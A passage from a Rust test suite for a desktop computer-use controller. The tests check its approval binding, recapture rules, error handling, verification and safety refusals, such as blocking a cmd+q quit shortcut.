    let tail = &calls[calls.len() - 2..];
    assert_eq!(tail[0].name, "bring_to_front");
    assert_eq!(tail[1].name, "click");
    assert_eq!(tail[1].args.get("delivery_mode").and_then(Value::as_str), Some("foreground"));
    assert!(!tail[1].args.contains_key("bring_to_front"));
    h.controller.close().await;
}

/// ts: focus_app resolves bundle ids, optionally raises, and captures the exact target
#[tokio::test]
async fn focus_app_resolves_bundle_ids_optionally_raises_and_captures_the_exact_target() {
    let h = harness(false, 0);
    let res = approved(
        &h.controller,
        "focus",
        &json!({ "action": "focus_app", "app": "com.apple.Safari", "raise_window": true, "capture_after": true }),
    )
    .await
    .unwrap();
    let names: Vec<String> = h.session.calls().into_iter().map(|c| c.name).collect();
    // Preview resolves during approval; execute resolves again and binds only then.
    assert_eq!(
        names,
        vec!["list_windows", "list_apps", "list_windows", "list_apps", "bring_to_front", "get_window_state"]
    );
    assert_eq!(res.details.action, "focus_app");
    assert_eq!(res.details.captured_after, Some(true));
    assert_eq!(res.details.target.as_ref().unwrap().pid, 42);
    h.controller.close().await;
}

/// ts: focus_app reports completed foreground work when only capture_after fails
#[tokio::test]
async fn focus_app_reports_completed_foreground_work_when_only_capture_after_fails() {
    let h = harness(false, 0);
    h.session.set_sync_handler(|name, args, driver| {
        if name == "get_window_state" {
            json!({ "isError": true, "content": [{ "type": "text", "text": "capture unavailable" }] })
        } else if name == "bring_to_front" {
            json!({
                "content": [{ "type": "text", "text": "fronted" }],
                "structuredContent": { "effect": "brought_to_front" }
            })
        } else {
            driver.call(name, args)
        }
    });
    let res = approved(
        &h.controller,
        "focus-warn",
        &json!({ "action": "focus_app", "app": "com.apple.Safari", "raise_window": true, "capture_after": true }),
    )
    .await
    .unwrap();
    let payload = text_payload(&res);
    assert_eq!(payload.get("ok"), Some(&Value::Bool(true)));
    assert_eq!(payload.get("effect").and_then(Value::as_str), Some("brought_to_front"));
    assert!(payload.get("capture_warning").and_then(Value::as_str).unwrap_or_default().contains("Do not repeat"));
    assert_eq!(h.session.calls().iter().filter(|c| c.name == "bring_to_front").count(), 1);
    h.controller.close().await;
}

/// ts: surfaces the closed action result and drops values outside its enums
#[tokio::test]
async fn surfaces_the_closed_action_result_and_drops_values_outside_its_enums() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    h.session.set_sync_handler(|name, args, driver| {
        if name == "click" {
            // TS fixture `actionResult`: the content text is the summary.
            json!({
                "content": [{ "type": "text", "text": "AXPress returned but nothing changed." }],
                "structuredContent": {
                    "effect": "suspected_noop",
                    "route": "accessibility",
                    "delivery": { "mode": "background" },
                    "escalation": { "target": "pixel", "reason": "suspected_noop" },
                    "summary": "AXPress returned but nothing changed."
                }
            })
        } else if name == "set_value" {
            json!({
                "content": [{ "type": "text", "text": "set_value delivered" }],
                "structuredContent": {
                    "effect": "confirmed",
                    "route": "accessibility",
                    "delivery": { "mode": "background" },
                    "evidence": [
                        { "kind": "value_readback", "detail": "value read back as Blue" },
                        { "kind": "telepathy", "detail": "HIDE_ME" }
                    ],
                    "escalation": { "target": "elsewhere", "reason": "HIDE_ME" },
                    "summary": "set_value delivered"
                }
            })
        } else {
            driver.call(name, args)
        }
    });
    let r1 = approved(&h.controller, "noop", &json!({ "action": "click", "element": 0 })).await.unwrap();
    let p1 = text_payload(&r1);
    assert_eq!(p1.get("effect").and_then(Value::as_str), Some("suspected_noop"));
    assert_eq!(p1.get("route").and_then(Value::as_str), Some("accessibility"));
    assert_eq!(p1.get("delivery"), Some(&json!({ "mode": "background" })));
    assert_eq!(p1.get("escalation"), Some(&json!({ "target": "pixel", "reason": "suspected_noop" })));
    assert_eq!(p1.get("message").and_then(Value::as_str), Some("AXPress returned but nothing changed."));
    assert_eq!(r1.details.driver_effect.as_deref(), Some("suspected_noop"));
    assert_eq!(r1.details.driver_route.as_deref(), Some("accessibility"));
    assert_eq!(r1.details.escalation, Some(("pixel".to_owned(), "suspected_noop".to_owned())));

    capture(&h.controller, "ax").await;
    let r2 =
        approved(&h.controller, "val", &json!({ "action": "set_value", "element": 1, "value": "Blue" })).await.unwrap();
    let p2 = text_payload(&r2);
    assert_eq!(p2.get("evidence"), Some(&json!([{ "kind": "value_readback", "detail": "value read back as Blue" }])));
    assert_eq!(p2.get("escalation"), None);
    assert_eq!(r2.details.evidence.as_deref(), Some(&["value_readback".to_owned()][..]));
    // Nothing anywhere in the result (content blocks or details) carries the dropped values.
    assert!(!format!("{r2:?}").contains("HIDE_ME"));
    h.controller.close().await;
}

/// ts: a pre-0.15 verified/path result is contract drift and poisons the session
#[tokio::test]
async fn a_pre_0_15_verified_path_result_is_contract_drift_and_poisons_the_session() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    h.session.set_sync_handler(|name, args, driver| {
        if name == "click" {
            json!({ "content": [{ "type": "text", "text": "clicked" }], "structuredContent": { "verified": true, "path": "ax", "effect": "verified" } })
        } else {
            driver.call(name, args)
        }
    });
    let err = approved(&h.controller, "legacy", &json!({ "action": "click", "element": 0 })).await.unwrap_err();
    assert!(err.contains("outside the pinned contract"));
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Poisoned);
    h.controller.close().await;
}

/// ts: a stale element token becomes a recapture instruction and clears the capture
#[tokio::test]
async fn a_stale_element_token_becomes_a_recapture_instruction_and_clears_the_capture() {
    let h = harness(true, 0);
    capture(&h.controller, "som").await;
    let args = json!({ "action": "click", "element": 0 });
    let app = h.controller.approval_for(&args, None).await.unwrap().unwrap();
    h.controller.authorize("stale", &args, &app).unwrap();
    h.session.driver.lock().unwrap().call("get_window_state", json!({"pid": 42, "window_id": 7}).as_object().unwrap());
    let err = h.controller.execute("stale", &args, None).await.unwrap_err();
    assert_eq!(err.code(), Some("stale_element"));
    assert!(err.to_string().contains("Capture the window again"));
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    assert!(h.controller.approval_for(&args, None).await.unwrap_err().to_string().contains("latest capture"));
    capture(&h.controller, "som").await;
    approved(&h.controller, "fresh", &args).await.unwrap();
    h.controller.close().await;
}

/// ts: an element without a token is refused locally rather than addressed by index
#[tokio::test]
async fn an_element_without_a_token_is_refused_locally_rather_than_addressed_by_index() {
    let h = harness(false, 0);
    h.session.set_sync_handler(|name, args, driver| {
        let mut res = driver.call(name, args);
        if name == "get_window_state" {
            if let Some(elems) = res
                .as_object_mut()
                .and_then(|o| o.get_mut("structuredContent"))
                .and_then(Value::as_object_mut)
                .and_then(|s| s.get_mut("elements"))
                .and_then(Value::as_array_mut)
            {
                for e in elems {
                    if let Some(eo) = e.as_object_mut() {
                        eo.remove("element_token");
                    }
                }
            }
        }
        res
    });
    capture(&h.controller, "ax").await;
    let err = h.controller.approval_for(&json!({ "action": "click", "element": 0 }), None).await.unwrap_err();
    assert!(err.to_string().contains("no element token in the latest capture"));
    assert!(!h.session.calls().iter().any(|c| c.name == "click"));
    h.controller.close().await;
}

/// ts: a pixel action without the driver's same-session screenshot asks for a recapture
#[tokio::test]
async fn a_pixel_action_without_the_drivers_same_session_screenshot_asks_for_a_recapture() {
    let h = harness(true, 0);
    capture(&h.controller, "som").await;
    let args = json!({ "action": "click", "coordinate": [10, 10] });
    let app = h.controller.approval_for(&args, None).await.unwrap().unwrap();
    h.controller.authorize("px", &args, &app).unwrap();
    h.session
        .driver
        .lock()
        .unwrap()
        .call("get_window_state", json!({"pid": 42, "window_id": 7, "include_screenshot": false}).as_object().unwrap());
    let err = h.controller.execute("px", &args, None).await.unwrap_err();
    assert_eq!(err.code(), Some("snapshot_required"));
    assert!(err.to_string().contains("with a screenshot"));
    assert!(h.controller.approval_for(&args, None).await.unwrap_err().to_string().contains("fresh screenshot"));
    h.controller.close().await;
}

/// ts: ${code} drops the active target and asks to recapture an exact window
#[tokio::test]
async fn window_target_codes_drop_the_active_target_and_ask_to_recapture() {
    for code in
        ["ambiguous_window_target", "window_target_not_found", "window_id_not_found", "window_owner_pid_mismatch"]
    {
        let h = harness(false, 0);
        capture(&h.controller, "ax").await;
        let code_owned = code.to_owned();
        h.session.set_sync_handler(move |name, args, driver| {
            if name == "type_text" {
                ts_coded_refusal(
                    &code_owned,
                    &format!("{code_owned} from driver"),
                    json!({"pid": 42, "candidates": []}),
                )
            } else {
                driver.call(name, args)
            }
        });
        let args = json!({ "action": "type", "text": "hi" });
        let app = h.controller.approval_for(&args, None).await.unwrap().unwrap();
        h.controller.authorize(code, &args, &app).unwrap();
        let err = h.controller.execute(code, &args, None).await.unwrap_err();
        assert_eq!(err.code(), Some("target_unavailable"));
        assert!(err.to_string().contains("list_windows"));
        assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
        assert!(h.controller.approval_for(&args, None).await.unwrap_err().to_string().contains("No active window"));
        h.controller.close().await;
    }
}

/// ts: a refused effect inside a successful result is raised as that refusal
#[tokio::test]
async fn a_refused_effect_inside_a_successful_result_is_raised_as_that_refusal() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    h.session.set_sync_handler(|name, args, driver| {
        if name == "click" { refused_action("stale_element_token") } else { driver.call(name, args) }
    });
    let args = json!({ "action": "click", "element": 0 });
    let app = h.controller.approval_for(&args, None).await.unwrap().unwrap();
    h.controller.authorize("ref", &args, &app).unwrap();
    let err = h.controller.execute("ref", &args, None).await.unwrap_err();
    assert_eq!(err.code(), Some("stale_element"));
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    h.controller.close().await;
}

/// ts: uses a discovery timeout above the session default
#[tokio::test]
async fn uses_a_discovery_timeout_above_the_session_default() {
    let h = harness(false, 0);
    h.controller.execute("apps", &json!({ "action": "list_apps" }), None).await.unwrap();
    assert_eq!(h.session.calls()[0].timeout, Some(Duration::from_millis(COMPUTER_USE_DISCOVERY_TIMEOUT_MS)));
    assert!(COMPUTER_USE_DISCOVERY_TIMEOUT_MS > 30_000);
    h.controller.close().await;
}

/// ts: turns MCP logical errors into thrown tool errors without exposing structured data
#[tokio::test]
async fn turns_mcp_logical_errors_into_thrown_tool_errors_without_exposing_structured_data() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    let sentinel = screenshot_sentinel();
    let sent_c = sentinel.clone();
    h.session.set_sync_handler(move |name, args, driver| {
        if name == "click" {
            json!({
                "isError": true,
                "content": [{ "type": "text", "text": "stale element" }],
                "structuredContent": { "screenshot_b64": sent_c }
            })
        } else {
            driver.call(name, args)
        }
    });
    let err = approved(&h.controller, "bad", &json!({ "action": "click", "element": 0 })).await.unwrap_err();
    assert!(err.contains("stale element"));
    assert!(!err.contains(&sentinel));
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    h.controller.close().await;
}

/// ts: poisons on malformed output and never auto-restarts
#[tokio::test]
async fn poisons_on_malformed_output_and_never_auto_restarts() {
    let h = harness(false, 0);
    h.session.set_sync_handler(|_, _, _| json!({ "content": "not-an-array" }));
    let err = h.controller.execute("w1", &json!({ "action": "list_windows" }), None).await.unwrap_err();
    assert!(err.to_string().contains("malformed tool result"));
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Poisoned);
    let err2 = h.controller.execute("w2", &json!({ "action": "list_windows" }), None).await.unwrap_err();
    assert!(err2.to_string().contains("will not restart"));
    assert_eq!(h.factory_count.load(Ordering::SeqCst), 1);
    h.controller.close().await;
}

/// ts: cancellation poisons the generation and closes its helper
#[tokio::test]
async fn cancellation_poisons_the_generation_and_closes_its_helper() {
    let h = harness(false, 0);
    *h.session.handler.lock().unwrap() = Some(Arc::new(|_, _, opts| {
        Box::pin(async move {
            if let Some(c) = opts.cancel {
                c.cancelled().await;
            }
            Err(CuaDriverError::new("cancelled", "aborted"))
        })
    }));
    let cancel = CancellationToken::new();
    let c2 = cancel.clone();
    tokio::spawn(async move {
        tokio::time::sleep(Duration::from_millis(20)).await;
        c2.cancel();
    });
    let err = h.controller.execute("apps", &json!({ "action": "list_apps" }), Some(cancel)).await.unwrap_err();
    assert!(
        err.to_string().to_ascii_lowercase().contains("abort")
            || err.to_string().to_ascii_lowercase().contains("cancel")
    );
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Poisoned);
    h.controller.close().await;
    assert!(h.session.closed.load(Ordering::SeqCst));
    assert!(h.host.shutdown_count.load(Ordering::SeqCst) >= 1);
}

/// ts: strict close retains teardown errors even when ordinary cancellation already closed
#[tokio::test]
async fn strict_close_retains_teardown_errors_even_when_ordinary_cancellation_already_closed() {
    let h = harness(false, 0);
    h.controller.execute("apps", &json!({ "action": "list_apps" }), None).await.unwrap();
    *h.session.close_error.lock().unwrap() = Some("session failed".to_owned());
    *h.host.shutdown_error.lock().unwrap() = Some("broker failed".to_owned());
    h.controller.close().await;
    let err = h.controller.close_and_settle().await.unwrap_err();
    assert!(err.contains("teardown failed"));
}

/// ts: strict close waits for an in-flight driver mutation to unwind after abort
#[tokio::test]
async fn strict_close_waits_for_an_in_flight_driver_mutation_to_unwind_after_abort() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    let entered = Arc::new(Notify::new());
    let gate = Arc::new(Notify::new());
    let ent_c = Arc::clone(&entered);
    let gate_c = Arc::clone(&gate);
    let driver = Arc::clone(&h.session.driver);
    *h.session.handler.lock().unwrap() = Some(Arc::new(move |name, args, _| {
        let ent = Arc::clone(&ent_c);
        let g = Arc::clone(&gate_c);
        let d = Arc::clone(&driver);
        Box::pin(async move {
            if name == "set_value" {
                ent.notify_waiters();
                g.notified().await;
            }
            Ok(d.lock().unwrap().call(&name, &args))
        })
    }));
    let c1 = Arc::clone(&h.controller);
    let mut_task = tokio::spawn(async move {
        drop(approved(&c1, "fill", &json!({ "action": "set_value", "element": 1, "value": "Blue" })).await);
    });
    entered.notified().await;
    let settled = Arc::new(AtomicBool::new(false));
    let s_c = Arc::clone(&settled);
    let c2 = Arc::clone(&h.controller);
    let close_task = tokio::spawn(async move {
        drop(c2.close_and_settle().await);
        s_c.store(true, Ordering::SeqCst);
    });
    tokio::time::sleep(Duration::from_millis(20)).await;
    assert!(!settled.load(Ordering::SeqCst));
    gate.notify_waiters();
    drop(tokio::join!(mut_task, close_task));
    assert!(settled.load(Ordering::SeqCst));
}

/// ts: verify is read-only, keeps the capture, and maps verify_state predicates and outcomes
#[tokio::test]
async fn verify_is_read_only_keeps_the_capture_and_maps_verify_state_predicates_and_outcomes() {
    let h = harness(true, 0);
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|_| {
        vec![
            json!({ "role": "AXTextField", "label": "Name", "value": "Ada", "frame": { "x": 110, "y": 60, "w": 20, "h": 20 } }),
            json!({ "role": "AXButton", "label": "Save", "enabled": false, "frame": { "x": 150, "y": 60, "w": 20, "h": 20 } }),
        ]
    });
    capture(&h.controller, "som").await;
    let rev = h.controller.target_revision();
    let args = json!({
        "action": "verify",
        "expect": [
            { "element": { "label_contains": "name", "value_equals": "Ada" } },
            { "window": { "exists": true, "bounds": { "x": 100, "y": 50, "width": 200, "height": 100 } } }
        ],
        "timeout_ms": 0,
        "include_screenshot": true
    });
    assert!(h.controller.approval_for(&args, None).await.unwrap().is_none());
    let res = h.controller.execute("verify", &args, None).await.unwrap();
    let call = h.session.calls().last().unwrap().clone();
    assert_eq!(call.name, "verify_state");
    assert_eq!(
        Value::Object(call.args),
        json!({
            "pid": 42,
            "window_id": 7,
            "expect": [
                { "element": { "selector": { "label_contains": "name" }, "exists": true, "value_equals": "Ada" } },
                { "window": { "exists": true, "bounds": { "x": 100, "y": 50, "width": 200, "height": 100 } } }
            ],
            "timeout_ms": 0,
            "include_screenshot": true
        })
    );
    let payload = text_payload(&res);
    assert_eq!(payload.get("status").and_then(Value::as_str), Some("satisfied"));
    let statuses: Vec<String> = payload
        .get("predicates")
        .and_then(Value::as_array)
        .unwrap()
        .iter()
        .map(|p| p.as_object().and_then(|o| o.get("status")).and_then(Value::as_str).unwrap_or_default().to_owned())
        .collect();
    assert_eq!(statuses, vec!["satisfied", "satisfied"]);
    assert_eq!(res.details.verify_status.as_deref(), Some("satisfied"));
    assert!(matches!(res.content.get(1), Some(ToolContentBlock::Image { .. })));
    // Verifying never replaces the capture, so element 0 is still actionable.
    assert_eq!(h.controller.target_revision(), rev);
    approved(&h.controller, "after-v", &json!({ "action": "click", "element": 0 })).await.unwrap();

    capture(&h.controller, "som").await;
    let unsat = h
        .controller
        .execute(
            "v2",
            &json!({ "action": "verify", "expect": [{ "element": { "label_contains": "Save", "enabled": true } }] }),
            None,
        )
        .await
        .unwrap();
    assert_eq!(unsat.details.verify_status.as_deref(), Some("unsatisfied"));
    h.controller.close().await;
}

/// ts: verify surfaces unknown reasons, including untrusted web content
#[tokio::test]
async fn verify_surfaces_unknown_reasons_including_untrusted_web_content() {
    let h = harness(false, 0);
    h.session.driver.lock().unwrap().elements_fn =
        Arc::new(|_| vec![json!({ "role": "AXStaticText", "label": "Order placed", "in_web_content": true })]);
    capture(&h.controller, "ax").await;
    let res = h
        .controller
        .execute(
            "vw",
            &json!({
                "action": "verify",
                "expect": [{ "element": { "label_contains": "Order placed" } }],
                "include_screenshot": true
            }),
            None,
        )
        .await
        .unwrap();
    let payload = text_payload(&res);
    assert_eq!(payload.get("status").and_then(Value::as_str), Some("unknown"));
    assert_eq!(
        payload
            .get("predicates")
            .and_then(Value::as_array)
            .and_then(|p| p.first())
            .and_then(Value::as_object)
            .and_then(|p| p.get("unknown_reason"))
            .and_then(Value::as_str),
        Some("untrusted_source")
    );
    // A text-only model never asks the driver for the screenshot.
    assert_eq!(h.session.calls().last().unwrap().args.get("include_screenshot"), None);
    assert!(payload.get("note").and_then(Value::as_str).unwrap_or_default().contains("cannot read images"));
    assert_eq!(res.content.len(), 1);
    h.controller.close().await;
}

/// ts: verify requires an active window and a well-formed verification result
#[tokio::test]
async fn verify_requires_an_active_window_and_a_well_formed_verification_result() {
    let h = harness(false, 0);
    let err = h
        .controller
        .execute("v0", &json!({ "action": "verify", "expect": [{ "window": { "exists": true } }] }), None)
        .await
        .unwrap_err();
    assert!(err.to_string().contains("No active window"));
    capture(&h.controller, "ax").await;
    h.session.set_sync_handler(|name, args, driver| {
        if name == "verify_state" {
            json!({ "content": [{ "type": "text", "text": "ok" }], "structuredContent": { "status": "maybe" } })
        } else {
            driver.call(name, args)
        }
    });
    let err2 = h
        .controller
        .execute("vd", &json!({ "action": "verify", "expect": [{ "window": { "exists": true } }] }), None)
        .await
        .unwrap_err();
    assert!(err2.to_string().contains("verification result outside the pinned contract"));
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Poisoned);
    h.controller.close().await;
}

/// ts: menu is an approved foreground invoke_menu on the exact window
#[tokio::test]
async fn menu_is_an_approved_foreground_invoke_menu_on_the_exact_window() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    let args = json!({ "action": "menu", "menu_path": ["File", " Save As… "] });
    let app = h.controller.approval_for(&args, None).await.unwrap().unwrap();
    assert!(app.summary.contains("File") && app.summary.contains("Save As…"));
    assert!(app.summary.contains("VISIBLE FOREGROUND"));
    h.controller.authorize("menu", &args, &app).unwrap();
    let res = h.controller.execute("menu", &args, None).await.unwrap();
    let call = h.session.calls().last().unwrap().clone();
    assert_eq!(
        json!([call.name.as_str(), Value::Object(call.args)]),
        json!(["invoke_menu", { "pid": 42, "window_id": 7, "path": ["File", "Save As…"] }])
    );
    assert_eq!(res.details.driver_effect.as_deref(), Some("unverifiable"));
    assert_eq!(res.details.delivery_mode.as_deref(), Some("foreground"));
    assert!(!capture_still_usable(&h.controller).await);

    capture(&h.controller, "som").await;
    h.session.set_sync_handler(|name, args, driver| {
        if name == "invoke_menu" {
            json!({
                "isError": true,
                "content": [{ "type": "text", "text": "invoke_menu: no menu item titled Export" }],
                "structuredContent": {
                    "status": "refused",
                    "refusal": { "code": "menu_path_unavailable", "message": "no menu item titled Export" }
                }
            })
        } else {
            driver.call(name, args)
        }
    });
    let err = approved(&h.controller, "menu-missing", &json!({ "action": "menu", "menu_path": ["File", "Export"] }))
        .await
        .unwrap_err();
    assert!(err.contains("no menu item titled Export"), "{err}");
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    // The refused path still focused the app and pressed "File", so the pre-menu
    // elements and pixels no longer describe the window.
    assert!(!capture_still_usable(&h.controller).await);
    assert!(
        h.controller
            .approval_for(&json!({ "action": "click", "coordinate": [5, 5] }), None)
            .await
            .unwrap_err()
            .to_string()
            .contains("fresh screenshot")
    );
    h.controller.close().await;
}

/// ts: set_window_frame is an approved background frame change that invalidates the capture
#[tokio::test]
async fn set_window_frame_is_an_approved_background_frame_change_that_invalidates_the_capture() {
    let h = harness(true, 0);
    capture(&h.controller, "som").await;
    let args = json!({ "action": "set_window_frame", "x": 10, "y": 20, "width": 640, "height": 480 });
    let app = h.controller.approval_for(&args, None).await.unwrap().unwrap();
    for val in ["10", "20", "640", "480"] {
        assert!(app.summary.contains(val));
    }
    assert!(!app.summary.contains("FOREGROUND"));
    h.controller.authorize("frame", &args, &app).unwrap();
    let res = h.controller.execute("frame", &args, None).await.unwrap();
    let call = h.session.calls().last().unwrap().clone();
    assert_eq!(
        json!([call.name.as_str(), Value::Object(call.args)]),
        json!(["set_window_frame", { "pid": 42, "window_id": 7, "x": 10, "y": 20, "width": 640, "height": 480 }])
    );
    assert_eq!(res.details.driver_effect.as_deref(), Some("confirmed"));
    assert_eq!(res.details.evidence.as_deref(), Some(&["value_readback".to_owned()][..]));
    assert!(
        h.controller
            .approval_for(&json!({ "action": "click", "coordinate": [1, 1] }), None)
            .await
            .unwrap_err()
            .to_string()
            .contains("fresh screenshot")
    );
    assert!(!capture_still_usable(&h.controller).await);
    capture(&h.controller, "som").await;
    let verified = h.controller.execute("fc", &json!({ "action": "verify", "expect": [{ "window": { "bounds": { "x": 10, "y": 20, "width": 640, "height": 480 } } }] }), None).await.unwrap();
    assert_eq!(verified.details.verify_status.as_deref(), Some("satisfied"));
    h.controller.close().await;
}

/// ts: capture forwards a bounded max_image_dimension and caps elements locally
#[tokio::test]
async fn capture_forwards_a_bounded_max_image_dimension_and_caps_elements_locally() {
    let h = harness(true, 0);
    h.session.driver.lock().unwrap().elements_fn =
        Arc::new(|_| (0..30).map(|i| json!({ "role": "AXButton", "label": format!("B{i}") })).collect());
    let res = h.controller.execute("small", &json!({ "action": "capture", "app": "Safari", "mode": "som", "max_elements": 5, "max_image_dimension": 512 }), None).await.unwrap();
    let call = h.session.calls().last().unwrap().clone();
    assert_eq!(call.args.get("max_image_dimension").and_then(Value::as_f64), Some(512.0));
    // The driver walks a generous AX budget; the model gets only its 5 elements.
    assert!(call.args.get("max_elements").and_then(Value::as_f64).unwrap() >= 500.0);
    assert_eq!(res.details.element_count, Some(5));
    h.controller
        .execute(
            "vision-small",
            &json!({ "action": "capture", "app": "Safari", "mode": "vision", "max_image_dimension": 256 }),
            None,
        )
        .await
        .unwrap();
    assert_eq!(h.session.calls().last().unwrap().args.get("max_image_dimension").and_then(Value::as_f64), Some(256.0));
    let err = normalize_computer_use_args(&json!({ "action": "capture", "app": "Safari", "max_image_dimension": 64 }))
        .unwrap_err();
    assert!(err.to_string().contains("max_image_dimension"), "{err}");
    h.controller.close().await;
}

/// ts: the system prompt carries Computer Use guidance only when the tool is offered
#[test]
fn the_system_prompt_carries_computer_use_guidance_only_when_the_tool_is_offered() {
    let with: BTreeSet<String> = ["computer_use", "shell"].into_iter().map(str::to_owned).collect();
    let without: BTreeSet<String> = ["shell"].into_iter().map(str::to_owned).collect();
    let unscoped: BTreeSet<String> = ["computer_use"].into_iter().map(str::to_owned).collect();
    // The suffix the chat system prompt appends (`chat-system-prompt.ts` `computerUseSuffix`).
    let without_suffix = computer_use_system_prompt_section(&without).unwrap_or_default();
    assert!(!regex::Regex::new("computer_use|cua-driver").unwrap().is_match(without_suffix));
    for offered in [&with, &unscoped] {
        let prompt = computer_use_system_prompt_section(offered).unwrap();
        assert!(prompt.contains("computer_use"));
        let guidance = &prompt[prompt.find("computer_use").unwrap()..];
        // The rules the controller depends on: recapture, verify, untrusted content.
        for pattern in [
            r"(?i)latest capture",
            r"\bverify\b",
            r"(?i)untrusted",
            r"(?i)foreground",
            // cua-driver 0.36 behavior the model must plan around.
            r"changes_only read never carries or keeps element numbers",
            r"take a full capture before acting by number",
            r"(?i)closed menus do not appear in captures",
            r"(?i)never contain line breaks or tabs",
            r"only after a foreground_required error",
            r"write_not_applied[^.;]*another route",
            r"For any action, use delivery_mode foreground only after a foreground_required error",
            r"drag_released[^.;]*capture and check",
        ] {
            assert!(regex::Regex::new(pattern).unwrap().is_match(guidance), "missing: {pattern}");
        }
    }
    // The parameter schema repeats the rules where the model fills each field.
    let schema = computer_use_tool_parameters_schema();
    let props = schema.as_object().unwrap().get("properties").unwrap().as_object().unwrap();
    let describe = |field: &str| -> String {
        props
            .get(field)
            .and_then(Value::as_object)
            .and_then(|o| o.get("description"))
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_owned()
    };
    assert!(describe("text").contains("line breaks or tabs"));
    assert!(describe("delivery_mode").contains("only after a foreground_required error"));
    assert!(describe("delivery_mode").contains("after drag_released once a fresh capture shows nothing changed"));
    assert!(describe("changes_only").contains("never vision"));
}

/// ts: element drag refuses an element whose centre lies outside the captured window
#[tokio::test]
async fn element_drag_refuses_an_element_whose_centre_lies_outside_the_captured_window() {
    let h = harness(true, 0);
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|_| {
        vec![
            json!({ "role": "AXButton", "label": "Visible", "frame": { "x": 110, "y": 60, "w": 20, "h": 20 } }),
            json!({ "role": "AXButton", "label": "Below", "frame": { "x": 110, "y": 400, "w": 20, "h": 20 } }),
        ]
    });
    capture(&h.controller, "som").await;
    let err = h
        .controller
        .approval_for(&json!({ "action": "drag", "from_element": 0, "to_element": 1 }), None)
        .await
        .unwrap_err();
    assert_eq!(err.code(), Some("drag_frame_unavailable"));
    assert!(err.to_string().contains("outside the captured window"));
    assert!(!h.session.calls().iter().any(|c| c.name == "drag"));
    h.controller.close().await;
}

/// ts: ${code} with an unknown execution state asks to observe before any retry
#[tokio::test]
async fn unknown_execution_state_codes_ask_to_observe_before_any_retry() {
    for code in ["action_outcome_mismatch", "typed_output_mismatch", "tool_output_invalid"] {
        let h = harness(true, 0);
        capture(&h.controller, "som").await;
        let c = code.to_owned();
        h.session.set_sync_handler(move |name, args, driver| {
            if name == "type_text" {
                json!({
                    "isError": true,
                    "content": [{ "type": "text", "text": "internal output mismatch; the tool may have executed." }],
                    "structuredContent": { "code": c, "execution_state": "unknown" }
                })
            } else {
                driver.call(name, args)
            }
        });
        let args = json!({ "action": "type", "text": "hello" });
        let app = h.controller.approval_for(&args, None).await.unwrap().unwrap();
        h.controller.authorize(code, &args, &app).unwrap();
        let err = h.controller.execute(code, &args, None).await.unwrap_err();
        assert_eq!(err.code(), Some("execution_unknown"));
        assert!(err.to_string().contains("may already have taken effect"));
        assert!(err.to_string().contains("never repeat"));
        assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
        // Nothing captured before the uncertain action is reused.
        assert!(!capture_still_usable(&h.controller).await);
        assert!(
            h.controller
                .approval_for(&json!({ "action": "click", "coordinate": [1, 1] }), None)
                .await
                .unwrap_err()
                .to_string()
                .contains("fresh screenshot")
        );
        h.controller.close().await;
    }
}

/// ts: in an allowed chat, input actions run without a card but keep target binding and safety refusals
#[tokio::test]
async fn in_an_allowed_chat_input_actions_run_without_a_card_but_keep_target_binding_and_safety_refusals() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    let click = json!({ "action": "click", "element": 0 });

    // Without the allowed-chat authorization, an input action is not approved.
    let err = h.controller.execute("unapproved", &click, None).await.unwrap_err();
    assert!(err.to_string().contains("not approved"), "{err}");

    authorize_allowed_computer_use_action(&h.controller, "allowed-click", &click, None).await.unwrap();
    h.controller.execute("allowed-click", &click, None).await.unwrap();
    assert!(h.session.calls().iter().any(|c| c.name == "click"));

    // The authorization is bound to that exact call, not reusable.
    let reused = h.controller.execute("allowed-click", &click, None).await.unwrap_err().to_string();
    assert!(reused.contains("already used") || reused.contains("not approved"), "{reused}");
    capture(&h.controller, "ax").await;
    authorize_allowed_computer_use_action(&h.controller, "bound", &click, None).await.unwrap();
    let bound =
        h.controller.execute("bound", &json!({ "action": "click", "element": 1 }), None).await.unwrap_err().to_string();
    assert!(bound.contains("not approved") || bound.contains("changed after approval"), "{bound}");

    // Hard safety refusals still refuse in an allowed chat.
    let quit = authorize_allowed_computer_use_action(
        &h.controller,
        "quit",
        &json!({ "action": "key", "keys": "cmd+q" }),
        None,
    )
    .await
    .unwrap_err();
    assert!(quit.to_string().contains("destructive system shortcut"), "{quit}");
    // Observations need no grant at all.
    authorize_allowed_computer_use_action(&h.controller, "obs", &json!({ "action": "list_apps" }), None).await.unwrap();
    h.controller.close().await;
}

/// ts: a durable Bot's input action whose grant is revoked while its card waits never reaches the driver
#[tokio::test]
async fn a_durable_bots_input_action_whose_grant_is_revoked_while_its_card_waits_never_reaches_the_driver() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    let granted = Arc::new(AtomicBool::new(true));
    let revoked = Arc::new(AtomicUsize::new(0));
    let access: Arc<dyn BotComputerUseAccess> =
        Arc::new(MockBotAccess { granted: Arc::clone(&granted), revoked: Arc::clone(&revoked) });
    let click = json!({ "action": "click", "element": 0 });
    let res = bot_computer_use_approval(
        Arc::clone(&h.controller),
        "bot-click".to_owned(),
        click.clone(),
        None,
        Arc::clone(&access),
    )
    .await
    .unwrap();
    let approval = res.approval.expect("an input action carries an onAllow card");
    // Reset chat permissions runs while the card waits; then the person allows.
    granted.store(false, Ordering::SeqCst);
    let err = (approval.on_allow)().await.unwrap_err();
